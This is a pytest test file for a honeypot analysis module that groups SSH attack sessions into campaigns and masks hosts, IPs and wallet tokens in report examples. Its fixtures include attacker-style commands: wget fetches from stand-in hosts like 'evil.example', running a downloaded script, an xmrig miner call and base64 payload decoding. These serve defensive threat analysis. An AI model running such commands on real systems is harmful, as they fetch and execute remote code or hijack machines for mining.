"""Edge cases for analysis/campaigns.py: missing fingerprints, odd values, cost on long strings, table fields."""
import time

import numpy as np
import pandas as pd

from analysis.campaigns import COLUMNS, _example, group, normalize
from analysis.report import safe

T = pd.Timestamp("2026-12-05T10:00Z")


def frame(*rows, index=None):
    base = {"session": "s", "src_ip": "203.0.113.1", "hassh": "h1", "client_version": "SSH-2.0-Go",
            "commands": [], "logins": [("root", "pw", False)], "start": T, "end": T}
    return pd.DataFrame([{**base, **r} for r in rows], index=index)


def test_missing_fingerprint():
    cmds = ["uname -a"]
    s, camps = group(frame({"hassh": None, "commands": cmds}, {"hassh": float("nan"), "commands": cmds},
                           {"hassh": pd.NA, "commands": cmds}, {"hassh": "h1", "commands": cmds}))
    assert s["campaign_id"].iloc[0] == s["campaign_id"].iloc[1] == s["campaign_id"].iloc[2]
    assert s["campaign_id"].iloc[0] != s["campaign_id"].iloc[3]
    no_col = frame({"commands": cmds}).drop(columns=["hassh"])
    _, camps = group(no_col)
    assert camps.iloc[0]["hassh"] is None and camps.iloc[0]["kind"] == "cmd"


def test_no_fingerprint_gets_no_campaign():
    s, camps = group(frame({"hassh": None, "client_version": None, "logins": []},
                           {"hassh": float("nan"), "client_version": None, "logins": [], "src_ip": "203.0.113.9"},
                           {"hassh": None, "client_version": "SSH-2.0-Go", "logins": []}))
    assert s["campaign_id"].iloc[0] is None and s["campaign_id"].iloc[1] is None
    assert s["campaign_id"].iloc[2] is not None
    assert list(camps["sessions"]) == [1] and all(t == [] for t in s["techniques"])
    _, camps = group(frame({}).drop(columns=["hassh", "client_version"]))
    assert camps.empty and list(camps.columns) == COLUMNS


def test_arithmetic_numbers_masked():
    assert normalize("echo $((12*7+3))") == "echo $((<N>*<N>+<N>))"
    assert normalize("echo 12 $((1+2))") == "echo 12 $((<N>+<N>))"  # outside $((...)) short numbers stay
    s, _ = group(frame({"commands": ["echo $((5*6+1))", "uname"]}, {"commands": ["echo $((9*2+4))", "uname"]}))
    assert s["campaign_id"].nunique() == 1
    assert _example("echo $((12*7+3))") == "echo $((<N>*<N>+<N>))"


def test_random_file_name_masked_before_keying():
    a, b = "Xq7Rt2LmZp9Wk4Vb8Nc3Ys", "Hd5Jf8Gs2Ka9Lp4Mn7Bq1Wt"  # synthetic random names, 22 and 24 chars
    s, _ = group(frame({"commands": [f"scp -t /bin/{a}", f"/bin/{a}", f"rm /bin/{a}"]},
                       {"commands": [f"scp -t /bin/{b}", f"/bin/{b}", f"rm /bin/{b}"]}))
    assert s["campaign_id"].nunique() == 1
    assert normalize(f"/bin/{a}") == "/bin/<TOKEN>" and normalize("/bin/shortname") == "/bin/shortname"


def test_payload_and_wallet_outside_path_stay_apart():
    w1, w2 = "4" + "Ab3" * 31 + "x", "4" + "Cd7" * 31 + "y"  # synthetic wallet-like tokens
    b1, b2 = "QWxhZGRpbjpvcGVuIHNlc2FtZTEyMzQ1", "QWxhZGRpbjpvcGVuIHNlc2FtZTk4NzY1"  # synthetic base64
    for x, y in ((f"./m -u {w1}", f"./m -u {w2}"), (f"echo {b1} | base64 -d", f"echo {b2} | base64 -d")):
        s, _ = group(frame({"commands": [x]}, {"commands": [y]}))
        assert s["campaign_id"].nunique() == 2, x
        assert _example(x) == _example(y)  # the report still masks them


def test_prefix_campaigns_marked():
    full = [f"step{i}" for i in range(10)]
    s, camps = group(frame({"commands": full}, {"commands": full[:7]}, {"commands": full[:6], "hassh": "h2"},
                           {"commands": full[:5]}))
    by = camps.set_index("campaign_id")
    parent = s["campaign_id"].iloc[0]
    assert by.loc[s["campaign_id"].iloc[1], "prefix_of"] == parent  # 7 commands, same HASSH
    assert pd.isna(by.loc[s["campaign_id"].iloc[2], "prefix_of"])  # other HASSH
    assert pd.isna(by.loc[s["campaign_id"].iloc[3], "prefix_of"])  # 5 commands or fewer
    assert pd.isna(by.loc[parent, "prefix_of"])
    s, camps = group(frame({"commands": full, "hassh": None}, {"commands": full[:7], "hassh": None}))
    assert camps["prefix_of"].isna().all()  # no HASSH, no "same HASSH" claim


def test_odd_commands():
    s, _ = group(frame({"commands": None}, {"commands": float("nan")}, {"commands": "uname"},
                       {"commands": [1.5, None, "", "   "]}))
    assert s["campaign_id"].nunique() == 1 and all(t == [] for t in s["techniques"])
    _, camps = group(frame({"commands": None}))
    assert camps.iloc[0]["kind"] == "login"
    s, camps = group(frame({"commands": [None, "uname -a"]}))
    assert camps.iloc[0]["kind"] == "cmd" and s["techniques"].iloc[0] == ["T1082"]
    assert normalize(None) == normalize(1.5) == normalize(b"x") == ""


def test_connect_only_kind():
    s, camps = group(frame({"logins": []}, {"logins": float("nan"), "hassh": None}))
    assert list(camps["kind"]) == ["connect", "connect"]
    assert all(t == [] for t in s["techniques"])


def test_long_strings_are_linear():
    start = time.monotonic()
    for text in ("1." * 500_000, "a" * 1_000_000, "a." * 500_000, "a:" * 500_000, "x@" * 500_000,
                 "http:" * 200_000, "a1" * 500_000, "ab://" * 200_000, "$((" * 300_000, "$((1" * 250_000):
        normalize(text)
        _example(text)
    assert time.monotonic() - start < 10


def test_example_commands_normalized():
    cmds = ["wget http://198.51.100.7/a.sh", "ping 198.51.100.7", "./a.sh 4444", "chmod +x a.sh", "ls", "id"]
    _, camps = group(frame({"commands": cmds}))
    ex = camps.iloc[0]["example_commands"]
    assert ex == ["wget <URL>", "ping <IP>", "./a.sh <N>", "chmod +x a.sh", "ls"]
    assert not any("198.51" in e or "://" in safe(e) for e in ex)


def test_example_masks_domains_and_wallets():
    wallet = "4" + "Ab3" * 31 + "x"  # synthetic, 95 characters
    cases = {
        "wget evil.example/x": "wget <HOST>/x",
        "curl -s ip-check.example": "curl -s <HOST>",
        "wget 198.51.100.7.evil.example/x": "wget <IP>.<HOST>/x",
        "wget evil_host.example/a": "wget <HOST>/a",
        "wget ｅｖｉｌ。example": "wget <HOST>",
        "wget evil\u200b.example": "wget <HOST>",
        "wget evil.sh/x": "wget <HOST>/x",  # a deliberate TLD/extension collision, no real host meant
        f"./xmrig -u {wallet} -p x": "./xmrig -u <TOKEN> -p x",
        "chmod +x x.sh; ./x.sh": "chmod +x x.sh; ./x.sh",
        "cat /etc/hosts": "cat /etc/hosts",
        "cd /tmp/a.b && ./x.tar.gz": "cd /tmp/a.b && ./x.tar.gz",  # a dotted path stays a path
        "wget http://x/y; wget //evil.example/x": "wget <URL>; wget //<HOST>/x",
        "wget evil\u0130.example/x": "wget <HOST>/x",  # İ lower-cases to i + a combining dot
        "wget \u0939\u093f\u0928\u094d\u0926\u0940.example/x": "wget <HOST>/x",  # Indic vowel signs
        "echo \U0001d403\U0001d404\U0001d400\U0001d403\U0001d401\U0001d404\U0001d404\U0001d405" + "1234": "echo <N>",  # bold DEADBEEF1234
        "uname -a": "uname -a",
    }
    for cmd, want in cases.items():
        assert _example(cmd) == want, cmd
    assert _example(None) == ""
    # Masking is for examples only: two sessions differing only in a domain stay in different campaigns.
    s, camps = group(frame({"commands": ["wget a.example/x"]}, {"commands": ["wget b.example/x"]}))
    assert s["campaign_id"].nunique() == 2 and set(camps["example_commands"].map(tuple)) == {("wget <HOST>/x",)}


def test_filtered_index_and_table_fields():
    t2 = T + pd.Timedelta(hours=2)
    logins = [("root", "a", False), ("admin", "b", False), ("root", "c", True)]
    s = frame({"src_ip": "203.0.113.1", "commands": ["uname -a"], "logins": logins},
              {"src_ip": "203.0.113.2", "commands": ["UNAME   -a"], "logins": logins, "end": t2},
              {"src_ip": "203.0.113.2", "commands": ["wget http://x/y"], "logins": [("k", None, False)]},
              index=[3, 7, 9])
    out, camps = group(s)
    assert list(out.index) == [3, 7, 9] and out.loc[3, "campaign_id"] == out.loc[7, "campaign_id"]
    row = camps.iloc[0]
    assert (row["sessions"], row["ips"], row["first_seen"], row["last_seen"]) == (2, 2, T, t2)
    assert row["top_usernames"] == ["root", "admin"]
    assert row["shared_credential_lists"] == [(("root", "a"), ("admin", "b"), ("root", "c"))]
    assert row["techniques"] == ["T1082"] and row["example_commands"] == ["uname -a"]
    assert camps.iloc[1]["shared_credential_lists"] == []  # a public-key attempt is not a credential list
    many = frame({"commands": [f"cmd{i}" for i in range(9)], "logins": [(f"u{i}", "p", False) for i in range(9)]})
    row = group(many)[1].iloc[0]
    assert len(row["top_usernames"]) == 5 and len(row["example_commands"]) == 5 and row["commands"] == 9
    out, camps = group(frame({}).iloc[0:0])
    assert camps.empty and list(camps.columns) == COLUMNS and "campaign_id" in out


def test_odd_logins_skipped():
    s, camps = group(frame({"logins": [None, ("only",), (1, 2, False), ("root", "pw", False)]},
                           {"logins": np.array([("root", "pw", False)], dtype=object)}))
    assert camps.iloc[0]["top_usernames"] == ["root"]
